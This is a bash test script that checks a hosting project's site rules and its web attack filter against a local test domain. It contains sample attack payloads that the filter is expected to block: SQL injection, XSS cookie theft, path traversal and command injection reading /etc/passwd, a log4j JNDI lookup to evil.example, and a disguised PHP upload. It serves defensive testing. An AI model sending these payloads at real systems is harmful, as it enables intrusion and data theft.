#!/usr/bin/env bash
# SPDX-License-Identifier: AGPL-3.0-only
#
# Checks a site's rules and the filter for attacks (ADR-0040), for the browser test of
# the server checks (docs/testing.md), which sets them; account.sh runs it for its
# actions. Run it as root, after `server.sh pebble`:
#
#   rules.sh rules-visits NAME UID SITE DOMAIN USER PASSWORD
#       /old leads to /new, and /go/* elsewhere for now; /private wants USER's password,
#       however somebody writes the path; /office lets nobody in from here
#   rules.sh rules-page NAME UID SITE DOMAIN TEXT
#       puts a page for "not found" into a static site, which visitors then get
#   rules.sh rules-told NAME UID SITE DOMAIN
#       an attack reaches the site, and is told of
#   rules.sh rules-refused NAME UID SITE DOMAIN OTHER_DOMAIN
#       attacks do not reach the site, and what people do does; a flood of large requests
#       slows the other site down little; the filter gets at nothing, and the sites go on
#       without it
#   rules.sh rules-excepted NAME UID SITE DOMAIN
#       the attack of rules-told is one no longer, at its path alone
#   rules.sh rules-off NAME UID SITE DOMAIN
#       nothing of it is left, and nothing runs that nobody needs
#
# Each check prints "ok" or "FAIL" with what it found; the script exits 1
# when any fails.
set -euo pipefail
export LC_ALL=C.UTF-8 # sort, and messages, alike on every system

pebble_root=/var/tmp/ik-server-checks/acme/root.pem
failures=0

ok() { printf 'ok    %s\n' "$*"; }
fail() {
	printf 'FAIL  %s\n' "$*"
	failures=$((failures + 1))
}
# expect WHAT GOT WANT, where WANT is a pattern
expect() {
	# shellcheck disable=SC2053 # want is a pattern
	if [[ $2 == $3 ]]; then ok "$1: ${2:0:200}"; else fail "$1: got '${2:0:300}', want '$3'"; fi
}
usage() {
	sed -n '8,24p' "$0" >&2
	exit 2
}

[[ $EUID -eq 0 ]] || {
	echo "rules.sh: run me as root" >&2
	exit 2
}
(($# >= 5)) || usage
action=$1 name=$2 uid=$3 site=$4 domain=$5
shift 5
[[ $name =~ ^[a-z][a-z0-9]*$ && $uid =~ ^[0-9]+$ && $site =~ ^[a-z0-9][a-z0-9-]*$ && $domain =~ ^[a-z0-9.-]+$ ]] || usage
public=/home/$name/sites/$site/public
work=$(mktemp -d)
trap 'rm -rf -- "${work:?}"' EXIT

# Root's checks over loopback pass the rules. A visitor comes from another address, such
# as this server's own.
self=$(hostname -I | cut -d' ' -f1)
curls=(curl -s --noproxy '*' --cacert "$pebble_root" --max-time 30 --path-as-is)

# ask PATH ARGS: a visitor asks; prints the status and where it leads
ask() {
	local status
	status=$("${curls[@]}" --resolve "$domain:443:$self" -o "$work/page" -D "$work/head" -w '%{http_code}' "${@:2}" "https://$domain$1") || true
	# AlmaLinux 9 has a curl that cannot print a single header.
	printf '%s %s\n' "$status" "$(tr -d '\r' <"$work/head" | sed -n 's/^[Ll]ocation: *//p' | tail -n 1)" | sed 's/ $//'
}

# within SECONDS PATTERN PATH ARGS: waits until the answer is like that; $out is the last
within() {
	local until=$((SECONDS + $1)) want=$2
	shift 2
	while out=$(ask "$@"); do
		# shellcheck disable=SC2053 # want is a pattern
		[[ $out != $want ]] || return 0
		((SECONDS < until)) || return 1
		sleep 1
	done
}

attack='/?ik=1%27%20UNION%20SELECT%20user_pass%20FROM%20wp_users--%20'
filter=innkeeper-filter.service

rules_visits() {
	(($# == 2)) || usage
	local user=$1 password=$2 p _
	# The headers were set last: with them, all of it is there.
	careful() { "${curls[@]}" --resolve "$domain:443:$self" -o /dev/null -D - "https://$domain/" | tr -d '\r' | grep -ciE '^(x-content-type-options: nosniff|strict-transport-security: max-age=31536000|x-frame-options: SAMEORIGIN)$' || true; }
	for _ in $(seq 60); do
		[[ $(careful) != 3 ]] || break
		sleep 1
	done
	expect "the headers" "$(careful)" 3
	if within 60 "301 /new" /old; then ok "/old leads to /new"; else fail "/old: $out"; fi
	expect "with what came after it" "$(ask '/old?a=b')" "301 /new[?]a=b"
	expect "below /go, for now" "$(ask /go/a/b)" "302 https://far.iktest/x/a/b"
	expect "from an office that is not here" "$(ask /office/)" 403
	expect "said to come from there" "$(ask /office/ -H 'X-Forwarded-For: 203.0.113.7')" 403
	for p in /private /private/ /private/x //private /./private /x/../private /%70rivate /PRIVATE '/private;x=1' /private/../private/x '/private%2fx'; do
		expect "$p without a password" "$(ask "$p")" 401
	done
	expect "by another method" "$(ask /private -X DELETE)" 401
	expect "with another path in a header" "$(ask / -H 'X-Original-URL: /private')" 200
	expect "from the project's own programs" "$(setpriv --reuid="$uid" --regid="$uid" --clear-groups "${curls[@]}" -k --resolve "$domain:443:127.0.0.1" -o /dev/null -w '%{http_code}' "https://$domain/private")" 401
	expect "with a wrong one" "$(ask /private -u "$user:wrong")" 401
	expect "with the right one, the site answers" "$(ask /private -u "$user:$password")" 404
	if grep -rqF -- "$password" /var/lib/innkeeper/edge /var/lib/innkeeper/agent 2>/dev/null; then fail "the password is on the disk"; else ok "the password is not on the disk"; fi
}

rules_page() {
	(($# == 1)) || usage
	install -o "$uid" -g innkeeper-web -m 0640 /dev/stdin "$public/404.html" <<<"<p>$1</p>"
	if within 60 404 /ik-none -H 'Accept: text/html' && grep -qF "$1" "$work/page"; then ok "the site's own page for what is not there"; else fail "$out: $(head -c 200 "$work/page")"; fi
	expect "for a picture that is not there" "$(ask /ik-none.png -H 'Accept: image/png')$(wc -c <"$work/page")" 4040
	rm -f "$public/404.html"
	ask /ik-none -H 'Accept: text/html' >/dev/null
	expect "without it, a page of Innkeeper's" "$(grep -o 'There is nothing here' "$work/page" | head -1)" "There is nothing here"
}

rules_told() {
	local _ got
	# The edge hears of the filter a moment after its socket is there. The first question that gets to it starts it.
	for _ in $(seq 60); do
		got=$(ask "$attack")
		if systemctl is-active --quiet $filter; then break; fi
		sleep 1
	done
	expect "an attack reaches the site" "$got" 200
	expect "the filter runs" "$(systemctl is-active $filter)" active
}

rules_refused() {
	(($# == 1)) || usage
	local other=$1 before after pid _
	if within 60 403 "$attack"; then ok "an attack is refused"; else fail "an attack: $out"; fi
	expect "in a form" "$(ask /wp-login.php --data-urlencode "log=admin' OR '1'='1" -d pwd=x)" 403
	expect "in JSON" "$(ask /wp-json/wp/v2/search -H 'Content-Type: application/json' -d '{"search":"<script>alert(document.cookie)</script>"}')" 403
	expect "a file of the server" "$(ask '/index.php?page=../../../../etc/passwd')" 403
	expect "a command" "$(ask '/index.php?host=127.0.0.1;cat+/etc/passwd')" 403
	# shellcheck disable=SC2016 # that is the attack
	expect "log4j, with a picture" "$(ask /wp-includes/images/w-logo-blue.png -A '${jndi:ldap://evil.example/a}')" 403
	expect "a program as a picture" "$(ask /wp-admin/async-upload.php -F 'f=@/dev/null;filename=x.php')" 403
	expect "headers without end" "$(ask / --http1.1 -H "X-A: $(head -c 60000 /dev/zero | tr '\0' x)" -H "X-B: $(head -c 8000 /dev/zero | tr '\0' x)")" 431
	expect "a page" "$(ask /)" 200
	expect "a search" "$(ask "/?s=what%27s+new+in+2026%3F")" 200
	expect "a letter" "$(ask /wp-comments-post.php --data-urlencode "comment=It's me: I'd like 2 or 3 of them, on day $RANDOM." -d comment_post_ID=1 -d author=x -d email=x@far.iktest)" "302 *"

	# A flood of the largest requests that it looks at, of one project, and somebody else.
	head -c 16000 /dev/urandom | base64 -w0 | tr '+/=' '   ' >"$work/large"
	other_takes() {
		for _ in 1 2 3 4 5; do "${curls[@]}" --resolve "$other:443:$self" -o /dev/null -w '%{time_total}\n' "https://$other/"; done | sort -n | sed -n 3p
	}
	before=$(other_takes)
	(for _ in $(seq 12); do (for _ in $(seq 15); do ask / --data-urlencode "a@$work/large" >>"$work/flood"; done) & done; wait) &
	sleep 3
	after=$(other_takes)
	wait
	if awk -v a="$after" -v b="$before" 'BEGIN { exit !(a < b * 3 + 0.25) }'; then ok "another site answers in $after s in a flood, and in $before s without"; else fail "a flood slows another site down: $after s, and $before s without"; fi
	ok "the flood got $(grep -oE '[1-5][0-9][0-9]' "$work/flood" | sort | uniq -c | xargs)"

	# What somebody could do who broke into the filter.
	pid=$(systemctl show -p MainPID --value $filter)
	expect "the filter runs as" "$(ps -o user:20= -p "$pid" | xargs)" innkeeper-filter
	expect "all that it sees of the server" "$(cd "/proc/$pid/root" && find . -xdev -mindepth 1 \( -type f -o -type s \) | sort | xargs) $(find "/proc/$pid/root/var/lib" "/proc/$pid/root/home" "/proc/$pid/root/etc" "/proc/$pid/root/run" -mindepth 1 -maxdepth 1 2>/dev/null | sed "s|^/proc/$pid/root||" | grep -vx /run/systemd | sort | xargs)" "./usr/libexec/innkeeper/ik-filter /var/lib/innkeeper-filter"
	expect "the network that it has" "$(nsenter -t "$pid" -n ip -br addr show | grep -cv '^lo ' || true)" 0
	expect "its memory" "$(awk '/^VmRSS/ { print int($2 / 1024) " MiB" }' "/proc/$pid/status")" "[1-9]* MiB"
	if setpriv --reuid="$uid" --regid="$uid" --clear-groups python3 -I -c 'import socket; socket.socket(socket.AF_UNIX).connect("/run/innkeeper-filter.sock")' 2>/dev/null; then fail "the project's programs ask the filter"; else ok "the project's programs do not get at the filter"; fi

	# Not all of it: systemctl may say that one process of the unit is gone already.
	systemctl kill --kill-whom=main -s KILL $filter
	expect "right after it was killed, a page" "$(ask /)" 200
	if within 20 403 "$attack"; then ok "it is there again, and refuses attacks"; else fail "after it was killed, an attack: $out"; fi
	systemctl stop innkeeper-filter.socket $filter
	expect "without it, the site goes on" "$(ask /)" 200
	systemctl start innkeeper-filter.socket
}

rules_excepted() {
	if within 60 200 "$attack"; then ok "it is no attack any longer"; else fail "it is still an attack: $out"; fi
	expect "elsewhere it is" "$(ask "/index.php${attack#/}")" 403
}

rules_off() {
	local _
	for _ in $(seq 60); do
		[[ $(ask /old) == 301* || -S /run/innkeeper-filter.sock ]] || break
		sleep 1
	done
	expect "/old" "$(ask /old)" 404
	expect "the filter" "$(systemctl is-active $filter innkeeper-filter.socket | sort -u | xargs)" inactive
	expect "it does not start with the server" "$(systemctl is-enabled innkeeper-filter.socket 2>&1 || true)" disabled
}

case $action in
rules-visits) rules_visits "$@" ;;
rules-page) rules_page "$@" ;;
rules-told) rules_told ;;
rules-refused) rules_refused "$@" ;;
rules-excepted) rules_excepted ;;
rules-off) rules_off ;;
*) usage ;;
esac

if ((failures > 0)); then
	echo "$failures check(s) failed"
	exit 1
fi
